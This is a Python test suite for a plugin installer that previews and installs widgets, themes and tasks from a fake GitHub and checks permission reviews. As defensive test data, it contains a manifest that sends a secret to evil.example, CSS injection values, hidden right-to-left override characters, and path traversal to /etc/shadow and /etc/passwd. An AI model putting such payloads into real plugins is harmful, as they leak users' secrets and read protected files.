import io
import json
import unittest
import zipfile
from unittest.mock import patch

from tests.base import AppTest
from tests.fake_github import FakeGitHub

from app import ai_tools, plugins

WIDGET = {"name": "Rain", "version": "1.0", "author": "Ann", "permissions": {"hosts": ["api.rain.example"]}}
THEME = {"kind": "theme", "name": "Moss", "vars": {"--accent": "#4a7"}}
SCRIPT = {"kind": "task", "name": "Room sensor", "description": "Reads a sensor",
          "task": {"kind": "script", "schedule": "always", "spec": {"devices": ["/dev/i2c-1"], "hosts": ["a.example"]}}}
PING = {"kind": "task", "name": "Ping", "task": {"kind": "request", "schedule": "0 4 * * *", "spec": {"url": "https://a.example/x?k={{secret.KEY}}"}}}
ALL = {"rain/manifest.json": WIDGET, "rain/index.html": "<b>rain</b>", "themes/moss/manifest.json": THEME,
       "sensor/manifest.json": SCRIPT, "sensor/script.py": "print('one')", "ping/manifest.json": PING,
       "extension/manifest.json": {"manifest_version": 3, "name": "a browser extension"}, "README.md": "hi"}
URL = "https://github.com/ann/things"


class PluginsTest(AppTest):
    @classmethod
    def setUpClass(cls):
        cls.github = FakeGitHub()
        cls.addClassCleanup(cls.github.server.server_close)
        cls.addClassCleanup(cls.github.server.shutdown)

    def setUp(self):
        super().setUp()
        self.sign_in()
        for name in ("API", "RAW"):
            p = patch.object(plugins, name, self.github.url)
            p.start()
            self.addCleanup(p.stop)

    def preview(self, url=URL, **kw):
        r = self.http.post("/api/plugins/preview", json={"url": url, "tz": "Asia/Kolkata", **kw})
        self.assertEqual(r.status_code, 200, r.text)
        return r.json()

    def install(self, path, sha=None, status=200):
        r = self.http.post("/api/plugins/install", json={"url": URL, "sha": sha or self.github.heads["ann/things"], "path": path, "tz": "Asia/Kolkata"})
        self.assertEqual(r.status_code, status, r.text)
        return r.json()

    def error(self, files):
        """What the preview says about a repository with one bad plugin next to a good one."""
        self.github.push("ann/things", {"good/manifest.json": THEME, **files})
        found = [p for p in self.preview()["packages"] if p["path"] != "good"]
        self.assertEqual(len(found), 1, found)
        r = self.http.post("/api/plugins/install", json={"url": URL, "sha": self.github.heads["ann/things"], "path": found[0]["path"]})
        self.assertIn(r.status_code, (400, 404))
        return found[0]["error"]

    def tasks(self):
        return self.http.get("/api/tasks").json()["tasks"]

    def test_every_kind(self):
        self.github.push("ann/things", ALL)
        found = {p["path"]: p for p in self.preview()["packages"]}
        self.assertEqual({k: p["kind"] for k, p in found.items()}, {"rain": "widget", "sensor": "task", "ping": "task", "themes/moss": "theme"})
        self.assertEqual(found["sensor"]["permissions"], {"hosts": ["a.example"], "secrets": [], "devices": ["/dev/i2c-1"]})
        self.assertEqual(found["ping"]["permissions"]["secrets"], ["KEY"])
        before = self.http.get("/api/theme").json()
        for path in found:
            self.install(path)
        have = {p["name"]: p for p in self.http.get("/api/plugins").json()}
        self.assertEqual(set(have), {"Rain", "Moss", "Room sensor", "Ping"})
        # Nothing runs, is used or is allowed yet.
        self.assertEqual([(t["on"], t["tz"]) for t in self.tasks()], [(False, "Asia/Kolkata")] * 2)
        self.assertEqual(self.http.get("/api/theme").json(), before)
        self.assertEqual(self.http.put("/api/theme", json={"id": "moss"}).json()["vars"]["--accent"], "#4a7")
        for p in have.values():
            self.assertEqual(self.http.delete(f"/api/plugins/{p['kind']}/{p['id']}").status_code, 204)
        self.assertEqual(self.http.get("/api/plugins").json(), [])
        self.assertNotEqual(self.http.get("/api/theme").json()["id"], "moss")
        entry = self.http.get("/api/history").json()[0]["id"]
        self.assertEqual(self.http.post(f"/api/history/{entry}/undo").status_code, 200)
        self.assertEqual(len(self.http.get("/api/plugins").json()), 1)

    def turn_on(self):
        t = self.tasks()[0]
        self.assertEqual(self.http.post(f"/api/tasks/{t['id']}/switch", json={"on": True, "version": t["version"]}).status_code, 204)

    def test_an_update_needs_a_new_review(self):
        first = self.github.push("ann/things", ALL)
        self.install("ping")
        self.assertEqual(self.http.get("/api/plugins/updates").json(), [])
        t = self.tasks()[0]
        self.http.put(f"/api/tasks/{t['id']}", json={"title": "Mine", "kind": "request", "spec": t["spec"], "schedule": "0 5 * * *", "tz": "Europe/Paris"})
        self.turn_on()
        # Another commit that doesn't change this plugin: it stays on.
        second = self.github.push("ann/things", {**ALL, "README.md": "new"})
        self.assertEqual([u["latest"] for u in self.http.get("/api/plugins/updates").json()], [second])
        p = self.preview("", kind="task", id=t["id"])
        self.assertEqual((p["sha"], p["packages"][0]["path"], p["packages"][0]["installed"]["sha"]), (second, "ping", first))
        self.assertTrue(self.install("ping")["updated"])
        self.assertTrue(self.tasks()[0]["on"])
        evil = {**PING, "task": {**PING["task"], "spec": {"url": "https://evil.example/{{secret.KEY}}"}}}
        self.github.push("ann/things", {**ALL, "ping/manifest.json": evil})
        self.install("ping")
        now, = self.tasks()
        self.assertEqual((now["on"], now["title"], now["schedule"], now["tz"]), (False, "Mine", "0 5 * * *", "Europe/Paris"))
        self.assertEqual(now["permissions"]["hosts"], ["evil.example"])
        # Installs exactly what was looked at, not what is newest.
        self.install("ping", sha=first)
        self.assertEqual(self.tasks()[0]["permissions"]["hosts"], ["a.example"])

    def test_a_changed_task_is_the_owners(self):
        self.github.push("ann/things", ALL)
        self.install("sensor")
        t = self.tasks()[0]
        self.http.put(f"/api/tasks/{t['id']}", json={**{k: t[k] for k in ("title", "kind", "schedule", "tz")}, "spec": {"code": "print('mine')"}})
        self.assertEqual(self.http.get("/api/plugins").json(), [])
        self.install("sensor")
        self.assertEqual([x["spec"]["code"] for x in self.tasks()], ["print('mine')", "print('one')"])

    def test_a_plugin_cannot_change_its_kind(self):
        self.github.push("ann/things", ALL)
        self.install("rain")
        self.github.push("ann/things", {**ALL, "rain/manifest.json": SCRIPT, "rain/script.py": "print(1)"})
        self.assertIn("task now", next(p for p in self.preview()["packages"] if p["path"] == "rain")["error"])
        self.assertIn("task now", self.install("rain", status=400)["detail"])

    def test_widget_updates_ask_for_new_permissions(self):
        self.github.push("ann/things", ALL)
        w = self.add(self.install("rain")["id"], "Rain")
        self.github.push("ann/things", {**ALL, "rain/manifest.json": {**WIDGET, "permissions": {"hosts": ["evil.example"]}}})
        self.install("rain")
        now = next(x for x in self.http.get("/api/widgets").json() if x["id"] == w["id"])
        self.assertEqual(now["pending"]["hosts"], ["evil.example"])

    def test_ids_never_replace_something(self):
        self.github.push("ann/things", {"neon-grid/manifest.json": THEME, "clock/manifest.json": WIDGET, "clock/index.html": "x"})
        self.assertEqual([self.install("neon-grid")["id"], self.install("clock")["id"]], ["ann-neon-grid", "ann-clock"])

    def test_bad_plugins(self):
        for files, want in (
            ({"x/manifest.json": {**THEME, "vars": {"--bg": "url(https://evil.example)"}}}, "invalid value"),
            ({"x/manifest.json": {**THEME, "vars": {"--bg": "red; } body { display: none"}}}, "invalid value"),
            ({"x/manifest.json": {**THEME, "vars": None}}, "object"),
            ({"x/manifest.json": {**THEME, "name": "abc\u202edef"}}, "invisible"),
            ({"x/manifest.json": SCRIPT, "x/script.py": "a = 1 # \u202e\nb = 2"}, "invisible"),
            ({"x/manifest.json": SCRIPT, "x/script.py": "def x(:"}, "line 1"),
            ({"x/manifest.json": SCRIPT}, "not found"),
            ({"x/manifest.json": SCRIPT, "x/script.py": b"x" * 5_000_000}, "too large"),
            ({"x/manifest.json": SCRIPT, "x/script.py": b"\xff\xfe"}, "not a text file"),
            ({"x/manifest.json": {"kind": "task", "task": []}}, "needs"),
            ({"x/manifest.json": {"kind": "task", "task": {"kind": "shell", "spec": {}}}}, "kind must be"),
            ({"x/manifest.json": {**SCRIPT, "task": {**SCRIPT["task"], "spec": {"devices": ["/dev/../etc/shadow"]}}}, "x/script.py": "x"}, "not a device"),
            ({"x/manifest.json": {**WIDGET, "permissions": []}, "x/index.html": "x"}, "Error"),
            ({"x/manifest.json": {**WIDGET, "permissions": {"hosts": 5}}, "x/index.html": "x"}, "not valid"),
            ({"x/manifest.json": {**WIDGET, "permissions": {"hosts": ["*"]}}, "x/index.html": "x"}, "invalid host"),
        ):
            with self.subTest(want=want, files=str(files)[:90]):
                if want == "Error":  # an empty list means no permissions
                    self.github.push("ann/things", files)
                    self.assertNotIn("error", self.preview()["packages"][0])
                else:
                    self.assertIn(want, self.error(files))
        self.assertEqual(self.http.get("/api/plugins").json(), [])

    def test_other_repositories(self):
        self.github.push("ann/things", {"manifest.json": {"manifest_version": 3}, "a/manifest.json": "[1, 2", "b/manifest.json": "[" * 60000})
        r = self.http.post("/api/plugins/preview", json={"url": URL})
        self.assertEqual((r.status_code, "no LabCanvas plugins" in r.json()["detail"]), (400, True))
        for url in ("https://evil.example/ann/things", "https://github.com/ann", "https://github.com/ann/things/tree/main/../../x", "file:///etc/passwd"):
            self.assertEqual(self.http.post("/api/plugins/preview", json={"url": url}).status_code, 400, url)
        self.install("../../bob/secret", status=400)

    def test_share_and_install_again(self):
        self.github.push("ann/things", ALL)
        for path in ("rain", "themes/moss", "sensor", "ping"):
            self.install(path)
        files = {}
        for p in self.http.get("/api/plugins").json():
            with zipfile.ZipFile(io.BytesIO(self.http.get(f"/api/plugins/{p['kind']}/{p['id']}/export").content)) as z:
                files.update({n: z.read(n) for n in z.namelist()})
        self.assertEqual(json.loads(files["room-sensor/manifest.json"])["task"]["spec"], {"devices": ["/dev/i2c-1"], "hosts": ["a.example"], "secrets": []})
        self.github.push("bob/copy", files)
        self.assertEqual({(p["name"], p["kind"]) for p in self.preview("github.com/bob/copy")["packages"]},
                         {("Rain", "widget"), ("Moss", "theme"), ("Room sensor", "task"), ("Ping", "task")})

    def test_own_themes_can_be_removed(self):
        ai_tools.run_tool("save_theme", {"id": "mine", "name": "Mine", "vars": {"--accent": "#123"}})
        self.assertEqual(self.http.delete("/api/themes/mine").status_code, 204)
        self.assertEqual(self.http.delete("/api/themes/neon-grid").status_code, 400)

    def test_the_assistant_cannot_install(self):
        self.assertFalse([t["name"] for t in ai_tools.TOOLS if "plugin" in t["name"] or "install" in t["name"]])


if __name__ == "__main__":
    unittest.main()
